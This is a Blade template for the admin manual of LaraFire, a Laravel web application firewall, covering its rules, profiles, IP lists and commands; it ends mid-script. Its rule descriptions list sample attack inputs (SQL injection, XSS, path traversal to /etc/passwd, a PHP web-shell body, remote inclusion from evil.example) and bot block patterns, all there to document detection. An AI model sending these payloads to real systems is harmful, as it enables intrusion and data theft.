@extends('firewall::layouts.master')

@section('breadcrumb')
<span class="breadcrumb-item active">{{ __('firewall::menu.firewall_manual') }}</span>
@endsection

@section('content')
@php
    $prefix = trim((string) config('firewall.route_prefix', 'admin'), '/');
    $basePath = '/'.($prefix === '' ? 'firewall' : $prefix.'/firewall');
    $settingsUrl = $canSettings ? route('admin.firewall.settings.index') : null;
    $rulesUrl = $canRules ? route('admin.firewall.rules.index') : null;
    $ipsUrl = $canIps ? route('admin.firewall.ips.index') : null;
    $logsUrl = $canLogs ? route('admin.firewall.logs.index') : null;

    $state = function (?bool $on): string {
        return match ($on) {
            true => '<span class="badge bg-success-subtle text-success-emphasis">On</span>',
            false => '<span class="badge bg-secondary-subtle text-secondary-emphasis">Off</span>',
            default => '<span class="badge bg-light text-muted">Unknown</span>',
        };
    };

    // What each detector looks at, what it blocks, and how to tune it.
    $rules = [
        'ip' => [
            'detects' => 'Requests from IPs on the blacklist — added by hand on the IP lists page or automatically by auto-block.',
            'examples' => ['Any request from an IP that was auto-blocked for repeated SQL injection attempts'],
            'risk' => 'None by itself; it only enforces the blacklist.',
            'tune' => 'Remove an IP from the blacklist to unblock it. Whitelisted IPs skip every rule.',
            'config' => 'middleware.ip',
        ],
        'sqli' => [
            'detects' => 'SQL injection: UNION SELECT, SELECT … FROM, INSERT INTO, DROP/TRUNCATE TABLE, always-true conditions (OR 1=1), time-based functions (SLEEP, BENCHMARK, WAITFOR DELAY) and comments right after a quote (admin\'--).',
            'examples' => ['?id=1 UNION SELECT password FROM users', "username=admin'--", "q=' OR '1'='1"],
            'risk' => 'Low. Password fields are never inspected. Free text such as "please select one from the list" can match the SELECT … FROM pattern.',
            'tune' => 'Exclude specific input names with except_inputs, or replace the patterns with your own custom rules.',
            'config' => 'middleware.sqli',
        ],
        'xss' => [
            'detects' => 'Cross-site scripting: <script>, javascript: URLs, inline event handlers (onerror=, onload=, …), <iframe>, <object>, <embed>, CSS expression().',
            'examples' => ['comment=<script>alert(1)</script>', 'name=<img src=x onerror=alert(1)>'],
            'risk' => 'Low. Rich-text editors that post raw HTML with iframes/embeds will be blocked.',
            'tune' => 'Add the editor field (e.g. "content") to except_inputs for xss and sanitize it in your app instead.',
            'config' => 'middleware.xss',
        ],
        'lfi' => [
            'detects' => 'Local file inclusion / path traversal: ../ and its encoded forms, /etc/passwd, /proc/self, win.ini.',
            'examples' => ['?file=../../../../etc/passwd', '?page=..%2f..%2fconfig'],
            'risk' => 'Very low.',
            'tune' => 'Rarely needs changes.',
            'config' => 'middleware.lfi',
        ],
        'php' => [
            'detects' => 'PHP stream wrappers and code injection: php://, phar://, data://, expect://, zip:// … and <?php.',
            'examples' => ['?page=php://filter/convert.base64-encode/resource=index', 'body containing <?php system($_GET[c]); ?>'],
            'risk' => 'Very low.',
            'tune' => 'Rarely needs changes.',
            'config' => 'middleware.php',
        ],
        'url' => [
            'detects' => 'Vulnerability scanners probing well-known paths: .env, wp-admin, wp-login, phpmyadmin, vendor/phpunit, *.php.bak, xmlrpc.php.',
            'examples' => ['GET /.env', 'GET /wp-login.php', 'GET /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php'],
            'risk' => 'Very low (unless your app really serves one of these paths).',
            'tune' => 'Add your own paths as custom rules in the "url" group (wildcards allowed, e.g. backup*.zip).',
            'config' => 'middleware.url',
        ],
        'login' => [
            'detects' => 'Repeated failed logins (credential stuffing / brute force) via Laravel\'s Failed auth event.',
            'examples' => ['10 wrong passwords from one IP within 15 minutes (Basic profile)'],
            'risk' => 'Low. Staff behind one office IP share the counter — whitelist the office IP.',
            'tune' => 'Thresholds come from the protection profile (or config in Custom).',
            'config' => 'middleware.login',
        ],
        'bot' => [
            'detects' => 'User-Agents that look like bots (bot, crawl, spider, curl, wget, python-requests, scrapy …) unless they are on the allow list, plus anything on the block list (HTTrack, WebCopier …).',
            'examples' => ['User-Agent: python-requests/2.31', 'User-Agent: HTTrack Website Copier'],
            'risk' => 'Low. Uptime monitors and partner integrations using curl may be blocked — add them to the allow list. Search engines (Googlebot, Bingbot …) are allowed by default.',
            'tune' => 'Custom rules in the "bot" group: Allow = permitted crawlers, Block = banned ones. Skipped for mobile and API channels.',
            'config' => 'middleware.bot',
        ],
        'agent' => [
            'detects' => 'Requests without a User-Agent (typical for scripts and scanners) and browsers/platforms/devices on your block list — or not on your allow list, if you set one.',
            'examples' => ['A request with an empty User-Agent header'],
            'risk' => 'Low for browsers. Skipped for mobile and API channels, whose clients often send no User-Agent.',
            'tune' => 'Custom rules in the "agent" group (Allow/Block, matched against the User-Agent).',
            'config' => 'middleware.agent',
        ],
        'session' => [
            'detects' => 'Tampered cookies carrying script payloads (<script, javascript:, event handlers). Laravel\'s own encrypted cookies are skipped.',
            'examples' => ['Cookie: theme="><script>…'],
            'risk' => 'Low.',
            'tune' => 'Skipped for mobile and API channels.',
            'config' => 'middleware.session',
        ],
        'rfi' => [
            'detects' => 'Remote file inclusion: full URLs (http://, https://, ftp://, www.) in input values or the request URL.',
            'examples' => ['?page=http://evil.example/shell.txt'],
            'risk' => 'Medium. Any form field that legitimately holds a URL is flagged — fields named url, website, link, avatar, image, message, content … are excluded by default.',
            'tune' => 'Add your URL field names to except_inputs for rfi. The browser\'s Referer header is not inspected.',
            'config' => 'middleware.rfi',
        ],
        'referrer' => [
            'detects' => 'Visits arriving from referring sites on your block list — or, once you set an allow list, from any site not on it (direct visits with no Referer are always allowed).',
            'examples' => ['Referer: https://spam-site.example/…'],
            'risk' => 'Does nothing until you add a list. An allow list is strict: links from search engines and social sites are blocked unless listed.',
            'tune' => 'Custom rules in the "referrer" group. Skipped for mobile and API channels.',
            'config' => 'middleware.referrer',
        ],
        'swear' => [
            'detects' => 'Words from your profanity list in submitted forms (POST, PUT, PATCH).',
            'examples' => ['A comment containing a listed word'],
            'risk' => 'Does nothing until you add words. Short words can match inside longer ones.',
            'tune' => 'Custom rules in the "swear" group (one word per rule).',
            'config' => 'middleware.swear',
        ],
        'country' => [
            'detects' => 'Visitors from countries you block (blocklist) or outside the countries you allow (allowlist).',
            'examples' => ['Allowlist BD, IN → a visitor from US is blocked'],
            'risk' => 'Depends on your list. Travelling staff and VPN users are affected.',
            'tune' => 'Settings → Country. Country comes from CDN headers (Cloudflare CF-IPCountry, CloudFront …) or an IP lookup.',
            'config' => 'middleware.country',
        ],
        'vpn' => [
            'detects' => 'Visitors coming through VPNs, anonymous proxies and (optionally) hosting/data-centre networks.',
            'examples' => ['A visitor using a commercial VPN exit node'],
            'risk' => 'Medium — many legitimate users use VPNs or corporate proxies.',
            'tune' => 'Settings → VPN. Set FIREWALL_IPINFO_TOKEN for more accurate detection.',
            'config' => 'middleware.vpn',
        ],
    ];

    $toc = [
        'intro' => 'How LaraFire works',
        'quick-start' => 'Quick start',
        'profiles' => 'Protection profiles',
        'rules' => 'Detection rules',
        'custom-rules' => 'Custom rules',
        'ip-lists' => 'IP lists & auto-block',
        'channels' => 'Channels (web, mobile, API)',
        'geo' => 'Country & VPN restrictions',
        'logs' => 'Attack logs, reports & alerts',
        'updates' => 'Updates',
        'troubleshooting' => 'Troubleshooting',
        'reference' => 'Reference',
    ];

    $envVars = [
        ['FIREWALL_ENABLED', 'true', 'Master switch. Set to false to bypass the whole WAF (emergency off).'],
        ['FIREWALL_PROFILE', 'empty', 'basic | standard | advanced | custom. A profile chosen in Settings wins.'],
        ['FIREWALL_WHITELIST', '127.0.0.1,::1 (local only)', 'Comma-separated IPs that skip every rule.'],
        ['FIREWALL_MIDDLEWARE_GROUPS', 'web,mobile,api', 'Laravel middleware groups the WAF is attached to.'],
        ['FIREWALL_AUTO_ATTACH', 'true', 'Attach the WAF to those groups automatically.'],
        ['FIREWALL_CHANNEL_WEB / _MOBILE / _API', 'true', 'Protect each channel.'],
        ['FIREWALL_UNKNOWN_CHANNELS', 'protect', 'protect = scan unlisted channels, skip = let them through.'],
        ['FIREWALL_BLOCK_CODE', '403', 'HTTP status returned to blocked requests.'],
        ['FIREWALL_BLOCK_REDIRECT', 'empty', 'Redirect blocked browsers to this URL instead.'],
        ['FIREWALL_BLOCK_VIEW', 'empty', 'Blade view to render for blocked requests (receives $ip).'],
        ['FIREWALL_JSON_BLOCK', 'true', 'JSON block responses for SPA/API stacks.'],
        ['FIREWALL_COUNTRY_MODE', 'disabled', 'disabled | blocklist | allowlist.'],
        ['FIREWALL_COUNTRY_BLOCK / _ALLOW', 'empty', 'ISO country codes, comma-separated (e.g. RU,CN).'],
        ['FIREWALL_COUNTRY_BLOCK_UNKNOWN', 'false', 'Block visitors whose country cannot be determined.'],
        ['FIREWALL_BLOCK_VPN / _PROXY / _HOSTING', 'true / true / false', 'What the VPN rule blocks.'],
        ['FIREWALL_IPINFO_TOKEN', 'empty', 'ipinfo.io token for better geo/VPN data.'],
        ['FIREWALL_NOTIFY_MAIL / _TO', 'false / empty', 'Email an alert for each detected attack.'],
        ['FIREWALL_REPORT_SCHEDULE, _FREQUENCY, _TIME, _DAY, _DAYS', 'false, daily, 09:00, 1, 7', 'Scheduled security report.'],
        ['FIREWALL_ROUTE_PREFIX', 'admin', 'Admin UI is served at /{prefix}/firewall.'],
        ['FIREWALL_AUTH_MODE', 'hybrid', 'hybrid | auth | permissions — who may open the admin UI.'],
        ['FIREWALL_UPDATE_CHECK', 'true', 'Look for new LaraFire releases.'],
        ['FIREWALL_WEB_UPDATE', 'true', 'Allow "Update now" from the browser.'],
        ['FIREWALL_COMPOSER / FIREWALL_PHP_BINARY', 'auto', 'Paths used by the updater.'],
    ];

    $commands = [
        ['php artisan larafire:install', 'Interactive installer (runtime, frontend, languages, migrations).'],
        ['php artisan larafire:help', 'Show commands, options and the current configuration.'],
        ['php artisan larafire:status', 'Is the firewall running? Shows the master switch and where it is set, the profile, engine, active rules, blocked IPs and today\'s attacks (--json).'],
        ['php artisan larafire:start', 'Turn the firewall on (the same master switch as in Settings; wins over FIREWALL_ENABLED, no config:clear needed).'],
        ['php artisan larafire:stop', 'Turn the firewall off: requests are not checked, blocked or logged until larafire:start. Asks for confirmation in production (--force to skip).'],
        ['php artisan larafire:restart', 'Clear the settings, rules and IP-list caches and turn the firewall on, so every change takes effect at once.'],
        ['php artisan larafire:dashboard', 'Dashboard summary and Firewall Health checks in the terminal (--json).'],
        ['php artisan larafire:ipsearch {ip}', 'Is an IP allowed, blocked or not listed? Includes its attack history.'],
        ['php artisan larafire:ipblock {ip}', 'Block an IP (--hours= for a temporary block, --reason=, --force to take it off the whitelist).'],
        ['php artisan larafire:ipunblock {ip}', 'Remove an IP from the blocklist.'],
        ['php artisan larafire:ipallow {ip}', 'Whitelist an IP so it skips every rule (--reason=).'],
        ['php artisan larafire:topips', 'Top 20 IPs by blocked requests (--limit=, --days=).'],
        ['php artisan larafire:update', 'Check for and install updates (--check, --force, --rollback).'],
        ['php artisan firewall:send-report', 'Email the security report now (--days=, --format=html|pdf|both, --scheduled).'],
        ['php artisan larafire:loadfakedata', 'Load demo IP lists and attack logs (--force).'],
        ['php artisan larafire:removefakedata', 'Remove only the demo data (--force).'],
        ['php artisan larafire:uninstall', 'Remove LaraFire (--keep-data, --keep-config, --remove-foundation).'],
    ];
@endphp

<div class="lf-manual-header d-flex align-items-center gap-3 mb-3">
    @if ($lfLogo = larafire_logo_src())
        <img src="{{ $lfLogo }}" alt="LaraFire" class="lf-manual-logo flex-shrink-0" width="200" height="66">
    @endif
    <div class="min-w-0">
        <h5 class="mb-0 fw-bold lh-sm">LaraFire Manual <span class="lf-manual-version">v{{ $version }}</span></h5>
        <div class="text-muted fs-xs mt-1">Everything you need to understand and configure the firewall</div>
    </div>
</div>

<div class="{{ larafire_grid() }} lf-manual">
    {{-- Table of contents --}}
    <div class="{{ larafire_col(3) }}">
        <div class="card mb-4 lf-manual-toc">
            <div class="card-body">
                <input type="search" class="form-control form-control-sm mb-3" id="lf-manual-search"
                    placeholder="Search the manual…" aria-label="Search the manual">
                <nav class="nav flex-column fs-sm" aria-label="Manual sections">
                    @foreach ($toc as $id => $label)
                        <a class="nav-link px-0 py-1" href="#{{ $id }}" data-toc="{{ $id }}">{{ $label }}</a>
                    @endforeach
                </nav>
                <hr>
                <div class="fs-xs text-muted">
                    Firewall: {!! $state($enabled) !!}<br>
                    Profile: <strong>{{ $profiles[$profile]['label'] ?? ucfirst($profile) }}</strong>
                </div>
            </div>
        </div>
    </div>

    {{-- Content --}}
    <div class="{{ larafire_col(9) }}">
        <div id="lf-manual-empty" class="alert alert-light border d-none">No section matches your search.</div>

        {{-- 1. Intro --}}
        <section id="intro" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">How LaraFire works</h2>
                <p>LaraFire is a Web Application Firewall (WAF) that runs inside your Laravel app. Every request on the protected middleware groups passes through these checks, in order:</p>
                <ol class="mb-3">
                    <li><strong>Skip lists</strong> — paths in <code>firewall.except</code> (health checks, Livewire, Horizon, the firewall admin itself …) and disabled channels pass straight through.</li>
                    <li><strong>Whitelist</strong> — allowlisted IPs skip every rule.</li>
                    <li><strong>Blacklist</strong> — blocked IPs are rejected immediately.</li>
                    <li><strong>Detection rules</strong> — each enabled rule inspects the request: form and query values, the URL, the User-Agent and (except for RFI) the Referer.</li>
                    <li><strong>Block &amp; log</strong> — a match returns <code>403</code> (or your redirect/view/JSON), is written to the attack log, and counts towards <strong>auto-block</strong>. Too many hits in a short window put the IP on the blacklist for a while.</li>
                </ol>
                <div class="alert alert-info fs-sm mb-0">
                    <strong>Golden rule:</strong> start with the <em>Basic</em> profile, watch the attack logs for a few days, then tighten. A firewall that blocks real visitors does more harm than good.
                </div>
            </div>
        </section>

        {{-- 2. Quick start --}}
        <section id="quick-start" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">Quick start</h2>
                <ol class="mb-0">
                    <li class="mb-2"><strong>Pick a protection profile.</strong> {!! $settingsUrl ? '<a href="'.$settingsUrl.'">Settings</a>' : 'Settings' !!} → Protection profile. <em>Basic</em> is safest; move to <em>Standard</em> once logs look clean.</li>
                    <li class="mb-2"><strong>Behind Cloudflare, a load balancer or nginx?</strong> Trust the proxy, otherwise every visitor looks like the proxy's IP and one auto-block locks everyone out. In <code>bootstrap/app.php</code>:
                        <pre class="bg-body-tertiary border rounded p-2 mt-2 mb-0 fs-xs">-&gt;withMiddleware(function (Middleware $middleware) {
    $middleware-&gt;trustProxies(at: '*'); // or your proxy IPs
})</pre></li>
                    <li class="mb-2"><strong>Whitelist your own IPs</strong> (office, VPN, monitoring) on {!! $ipsUrl ? '<a href="'.$ipsUrl.'">IP lists</a>' : 'IP lists' !!} or with <code>FIREWALL_WHITELIST</code>, so you can never lock yourself out.</li>
                    <li class="mb-2"><strong>Turn on alerts</strong> — email notifications and the scheduled report in Settings.</li>
                    <li><strong>Review the logs</strong> — {!! $logsUrl ? '<a href="'.$logsUrl.'">Attack logs</a>' : 'Attack logs' !!} show what was blocked and why. Unblock and tune anything that is a false positive.</li>
                </ol>
            </div>
        </section>

        {{-- 3. Profiles --}}
        <section id="profiles" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">Protection profiles</h2>
                <p>A profile is a one-click preset: it decides which detection rules run and how quickly offenders are auto-blocked. Your current profile is <strong>{{ $profiles[$profile]['label'] ?? $profile }}</strong>.</p>
                <ul>
                    @foreach ($profiles as $key => $meta)
                        <li><strong>{{ $meta['label'] }}</strong> — {{ $meta['tagline'] }}. {{ $meta['description'] }}</li>
                    @endforeach
                </ul>
                <p class="fs-sm">In <em>Basic</em>, <em>Standard</em> and <em>Advanced</em> the rule switches in Settings are locked. Choose <em>Custom</em> to set each rule yourself — your custom choices are kept even while a preset is active. Country and VPN restrictions are configured separately and apply in every profile.</p>
                @include('firewall::partials.profile-matrix', ['profiles' => $profiles, 'ruleLabels' => $ruleLabels])
            </div>
        </section>

        {{-- 4. Detection rules --}}
        <section id="rules" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">Detection rules</h2>
                <p class="fs-sm">The badge shows whether each rule is active right now. Change them in {!! $settingsUrl ? '<a href="'.$settingsUrl.'">Settings</a>' : 'Settings' !!} (Custom profile) or via the profile.</p>

                @foreach ($rules as $name => $rule)
                    <div class="border rounded p-3 mb-3 lf-manual-rule" id="rule-{{ $name }}">
                        <div class="d-flex flex-wrap align-items-center gap-2 mb-2">
                            <h3 class="h6 fw-semibold mb-0">{{ $ruleLabels[$name] ?? strtoupper($name) }}</h3>
                            {!! $state($ruleState[$name] ?? null) !!}
                            @if (! empty($customRuleGroups[$name]))
                                <span class="badge bg-warning-subtle text-warning-emphasis">{{ $customRuleGroups[$name] }} custom rule(s) active</span>
                            @endif
                        </div>
                        <p class="fs-sm mb-2">{{ $rule['detects'] }}</p>
                        <div class="fs-xs text-muted mb-1">Blocked examples:</div>
                        <ul class="fs-xs mb-2">
                            @foreach ($rule['examples'] as $example)
                                <li><code>{{ $example }}</code></li>
                            @endforeach
                        </ul>
                        <div class="fs-sm"><strong>Risk of blocking real users:</strong> {{ $rule['risk'] }}</div>
                        <div class="fs-sm"><strong>Tuning:</strong> {{ $rule['tune'] }}</div>
                        <div class="fs-xs text-muted mt-1">Config key: <code>firewall.{{ $rule['config'] }}</code></div>
                    </div>
                @endforeach

                <div class="border rounded p-3 mb-0">
                    <h3 class="h6 fw-semibold">Whitelist-only routes (<code>firewall.whitelist</code>)</h3>
                    <p class="fs-sm mb-2">Not a detector: a middleware you add to sensitive route groups so only allowlisted IPs can reach them.</p>
                    <pre class="bg-body-tertiary border rounded p-2 mb-0 fs-xs">Route::middleware(['web', 'auth', 'firewall.whitelist'])-&gt;prefix('backoffice')-&gt;group(…);</pre>
                </div>
            </div>
        </section>

        {{-- 5. Custom rules --}}
        <section id="custom-rules" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">Custom rules</h2>
                <p>On {!! $rulesUrl ? '<a href="'.$rulesUrl.'">Rules</a>' : 'Rules' !!} you can manage the patterns each detector uses without editing code. Every rule has:</p>
                <ul>
                    <li><strong>Group</strong> — the detector it belongs to (sqli, xss, bot, url …).</li>
                    <li><strong>Action</strong> — <em>Block</em>, or <em>Allow</em> for groups with allow lists (bot, agent, referrer).</li>
                    <li><strong>Match type</strong> — <em>Contains</em> (plain text, case-insensitive), <em>Wildcard</em> (<code>*</code> any text, <code>?</code> one character) or <em>Regex</em> (full PCRE with delimiters, e.g. <code>#union\s+select#i</code>).</li>
                </ul>
                <div class="alert alert-warning fs-sm">
                    <strong>Important:</strong> once a group has at least one enabled custom rule, those rules <em>replace</em> the built-in patterns of that group — they are not added on top. Use <strong>Generate defaults</strong> first to copy the built-in patterns, then edit or extend them.
                </div>
                <p class="fs-sm mb-0">Invalid regular expressions are skipped (and logged) instead of breaking requests. Changes apply immediately.</p>
            </div>
        </section>

        {{-- 6. IP lists --}}
        <section id="ip-lists" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">IP lists &amp; auto-block</h2>
                <ul>
                    <li><strong>Whitelist</strong> — always allowed, never scanned, never auto-blocked. Use for your office, VPN, CI and monitoring IPs. Also settable with <code>FIREWALL_WHITELIST</code>.</li>
                    <li><strong>Blacklist</strong> — always rejected. Entries can be permanent or expire (<em>blocked until</em>).</li>
                    <li><strong>Quick block</strong> — block an IP straight from the dashboard's recent-attacks list.</li>
                </ul>
                <p><strong>Auto-block</strong> adds an IP to the blacklist when it triggers the same rule too often. Example (Standard profile): 3 attack hits within 5 minutes → blocked for 30 minutes. Each profile's thresholds are listed in the <a href="#profiles">comparison</a>. Auto-blocked entries are marked as automatic and expire on their own.</p>
                <p class="fs-sm mb-0"><strong>Unblock someone:</strong> {!! $ipsUrl ? '<a href="'.$ipsUrl.'">IP lists</a>' : 'IP lists' !!} → Blacklist → delete the entry. It takes effect within a minute (cached).</p>
            </div>
        </section>

        {{-- 7. Channels --}}
        <section id="channels" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">Channels (web, mobile, API)</h2>
                <p>LaraFire sorts each request into a channel so browser-only checks don't break apps and API clients:</p>
                <ul>
                    <li>The <code>X-Client-Channel</code> header wins (any name: <code>mobile</code>, <code>pos</code>, <code>kiosk</code> …).</li>
                    <li>Otherwise <code>/api/*</code> is <strong>api</strong>, <code>/mobile/*</code> is <strong>mobile</strong>, everything else is <strong>web</strong>.</li>
                </ul>
                <p>Bot, User-Agent, Referrer and Session checks are skipped for <strong>mobile</strong> and <strong>api</strong>. Blocked SPA/API requests get JSON: <code>{"error":"firewall_blocked"}</code>.</p>
                <div class="fs-sm">Current channels:
                    @foreach ($channels as $name => $on)
                        <span class="me-2"><code>{{ $name }}</code> {!! $state($on) !!}</span>
                    @endforeach
                </div>
                <p class="fs-sm mt-2 mb-0">Unlisted channels are {{ config('firewall.unknown_channels', 'protect') === 'skip' ? 'skipped' : 'protected' }} (Settings → Unlisted channels).</p>
            </div>
        </section>

        {{-- 8. Geo --}}
        <section id="geo" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">Country &amp; VPN restrictions</h2>
                <p><strong>Country</strong> has three modes: <em>disabled</em>, <em>blocklist</em> (block listed countries) and <em>allowlist</em> (only listed countries may visit). Use two-letter ISO codes such as <code>BD, IN, US</code>. The country is read from CDN headers when present (Cloudflare <code>CF-IPCountry</code>, CloudFront, App Engine) and otherwise looked up by IP and cached.</p>
                <p><strong>VPN</strong> blocks VPNs and anonymous proxies, and optionally hosting/data-centre ranges (off by default — many legitimate services run there).</p>
                <p class="fs-sm mb-0">Both are configured in {!! $settingsUrl ? '<a href="'.$settingsUrl.'">Settings</a>' : 'Settings' !!} and are independent of the protection profile. For accurate data set <code>FIREWALL_IPINFO_TOKEN</code>.</p>
            </div>
        </section>

        {{-- 9. Logs --}}
        <section id="logs" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">Attack logs, reports &amp; alerts</h2>
                <ul>
                    <li><strong>Attack logs</strong> record the IP, rule, level, channel, URL, user agent and (trimmed) request data of every block. Blacklist and whitelist-only hits are <em>high</em> level.</li>
                    <li><strong>Dashboard</strong> shows trends, top attacking IPs, rules triggered and live attacks.</li>
                    <li><strong>Email alerts</strong> — Settings → Notifications sends a mail for each detected attack.</li>
                    <li><strong>Security report</strong> — view, print or download as PDF from <em>Report</em>, send it on demand, or schedule it daily/weekly in Settings.</li>
                </ul>
                <p class="fs-sm mb-0">Scheduled reports need Laravel's scheduler running (<code>php artisan schedule:run</code> every minute via cron), or call <code>php artisan firewall:send-report --scheduled</code> from your own cron.</p>
            </div>
        </section>

        {{-- 10. Updates --}}
        <section id="updates" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">Updates</h2>
                <p>LaraFire checks for new releases every {{ (int) config('firewall.updates.check_interval_hours', 12) }} hours and shows a notice on the Overview. {!! $settingsUrl ? '<a href="'.$settingsUrl.'#larafire-updates">Settings → Updates</a>' : 'Settings → Updates' !!} has <em>Check for updates</em> and <em>Update now</em>.</p>
                <ol>
                    <li><strong>Compatibility check</strong> — the new release must support your PHP and Laravel versions and required PHP extensions, and must not be a new major version. Composer then does a dry run of the whole dependency tree. If anything fails, the update is refused and nothing is changed.</li>
                    <li><strong>Backup</strong> — settings, custom rules, <code>composer.json</code>/<code>composer.lock</code> and a published <code>config/firewall.php</code> are saved to <code>storage/app/larafire/updates</code>.</li>
                    <li><strong>Install</strong> — Composer installs the new version, new LaraFire migrations run and caches are refreshed, with live progress.</li>
                    <li><strong>Verify or restore</strong> — the app is booted with the new code. If any step fails, the previous version and settings are restored automatically.</li>
                </ol>
                <p class="fs-sm mb-0">The web server needs write access to <code>composer.json</code>, <code>composer.lock</code> and <code>vendor/</code>. If it doesn't, run <code>php artisan larafire:update</code> over SSH. Major versions must be upgraded manually following the release notes.</p>
            </div>
        </section>

        {{-- 11. Troubleshooting --}}
        <section id="troubleshooting" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">Troubleshooting</h2>

                <h3 class="h6 fw-semibold">Real visitors are being blocked</h3>
                <ol class="fs-sm">
                    <li>Open {!! $logsUrl ? '<a href="'.$logsUrl.'">Attack logs</a>' : 'Attack logs' !!} and find their requests — the <em>rule</em> column says which detector fired.</li>
                    <li>Unblock their IP on the IP lists page (auto-block may have blacklisted it).</li>
                    <li>Switch to the <em>Basic</em> profile, or turn that one rule off in <em>Custom</em>.</li>
                    <li>If a specific form field triggers it, add the field name to that rule's <code>except_inputs</code>.</li>
                </ol>

                <h3 class="h6 fw-semibold">Everyone is blocked at once</h3>
                <p class="fs-sm">Almost always a reverse proxy that isn't trusted: every request appears to come from the proxy IP, so one auto-block hits everybody. Configure <code>trustProxies</code> (see <a href="#quick-start">Quick start</a>), then remove the proxy IP from the blacklist.</p>

                <h3 class="h6 fw-semibold">I locked myself out</h3>
                <p class="fs-sm">From the server, unblock and whitelist your IP:</p>
                <pre class="bg-body-tertiary border rounded p-2 fs-xs">php artisan larafire:ipunblock YOUR.IP
php artisan larafire:ipallow YOUR.IP --reason="Admin"</pre>
                <p class="fs-sm">Or switch the whole firewall off with <code>php artisan larafire:stop</code>, log in and fix the cause, then <code>php artisan larafire:start</code>. <code>FIREWALL_ENABLED=false</code> in <code>.env</code> only works while the switch has never been saved in Settings; the switch wins, and <code>larafire:status</code> shows which one is in charge.</p>

                <h3 class="h6 fw-semibold">Mobile app or API clients are blocked</h3>
                <p class="fs-sm">Send <code>X-Client-Channel: mobile</code> (or <code>api</code>) so browser-only checks are skipped, or serve them under <code>/api</code>. Partner servers with fixed IPs can be whitelisted.</p>

                <h3 class="h6 fw-semibold"><code>route:cache</code> fails: "Another route has already been assigned name [admin.firewall.…]"</h3>
                <p class="fs-sm">An older full <code>Modules/Firewall</code> module (with its own routes) is still in the app. LaraFire stays inactive while it is enabled; run <code>php artisan larafire:install</code> to back it up to <code>storage/app/larafire/</code> and replace it. Your rules, IP lists and logs are kept. To go back: <code>php artisan larafire:uninstall --restore-legacy-module</code>.</p>

                <h3 class="h6 fw-semibold">A change doesn't take effect</h3>
                <p class="fs-sm mb-0">Settings and rules are cached for up to 5 minutes and IP lists for 1 minute; saving in the admin clears them, and so does <code>php artisan larafire:restart</code>. If you edited <code>.env</code> or <code>config/firewall.php</code> with config caching on, run <code>php artisan config:clear</code>.</p>
            </div>
        </section>

        {{-- 12. Reference --}}
        <section id="reference" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">Reference</h2>

                <h3 class="h6 fw-semibold">Environment variables</h3>
                <div class="table-responsive mb-3">
                    <table class="table table-sm fs-xs align-middle">
                        <thead><tr><th>Variable</th><th>Default</th><th>Purpose</th></tr></thead>
                        <tbody>
                            @foreach ($envVars as [$var, $default, $purpose])
                                <tr><td><code>{{ $var }}</code></td><td class="text-nowrap">{{ $default }}</td><td>{{ $purpose }}</td></tr>
                            @endforeach
                        </tbody>
                    </table>
                </div>
                <p class="fs-sm">Every option, including patterns and thresholds, is documented in <code>config/firewall.php</code>. Publish it with <code>php artisan vendor:publish --tag=larafire-config</code>.</p>

                <h3 class="h6 fw-semibold">Artisan commands</h3>
                <div class="table-responsive mb-3">
                    <table class="table table-sm fs-xs align-middle">
                        <tbody>
                            @foreach ($commands as [$cmd, $what])
                                <tr><td class="text-nowrap"><code>{{ $cmd }}</code></td><td>{{ $what }}</td></tr>
                            @endforeach
                        </tbody>
                    </table>
                </div>

                <h3 class="h6 fw-semibold">Middleware</h3>
                <p class="fs-sm"><code>firewall.all</code> runs every enabled detector and is attached to <code>{{ implode(', ', (array) config('firewall.middleware_groups', [])) }}</code> automatically. Individual detectors are available as <code>firewall.sqli</code>, <code>firewall.xss</code>, <code>firewall.ip</code> … and <code>firewall.whitelist</code> for allowlist-only route groups.</p>

                <h3 class="h6 fw-semibold">Permissions</h3>
                <p class="fs-sm mb-0">With Spatie permissions installed and the Firewall permissions seeded, access is controlled per action: {{ implode(', ', \Larafire\Http\Controllers\FirewallManualController::PERMISSIONS) }}. Without them, any logged-in user can open the admin (auth mode <code>{{ config('firewall.auth.mode', 'hybrid') }}</code>). The admin UI lives at <code>{{ $basePath }}</code>.</p>
            </div>
        </section>
    </div>
</div>

<style>
    .lf-manual-toc { position: sticky; top: 1rem; }
    .lf-manual-toc .nav-link.active { font-weight: 600; color: var(--bs-primary, #0d6efd); }
    .lf-manual-section { scroll-margin-top: 1rem; }
    .lf-manual mark { padding: 0 .1em; }
    .lf-manual-logo { height: 44px; width: auto; }
    .lf-manual-header h5 { font-size: 1.15rem; }
    .lf-manual-version { display: inline-block; margin-left: .4rem; padding: .1rem .5rem; border-radius: 999px; font-size: .7rem; font-weight: 600; vertical-align: middle; color: #c2410c; background: rgba(249, 115, 22, .12); }
    @media (max-width: 575.98px) { .lf-manual-logo { height: 34px; } }
</style>

<script>
document.addEventListener('DOMContentLoaded', function () {
    const sections = Array.from(document.querySelectorAll('.lf-manual-section'));
    const links = Array.from(document.querySelectorAll('[data-toc]'));
    const search = document.getElementById('lf-manual-search');
    const empty = document.getElementById('lf-manual-empty');

    // Highlight the section in view.
    if ('IntersectionObserver' in window) {
        const observer = new IntersectionObserver((entries) => {
            entries.forEach((entry) => {
                if (entry.isIntersecting) {
                    links.forEach((a) => a.classList.toggle('active', a.dataset.toc === entry.target.id));
                }
            });
        }, { rootMargin: '-20% 0px -70% 0px' });
        sections.forEach((s) => observer.observe(s));
    }

    // Filter sections (and individual rule cards) by text.
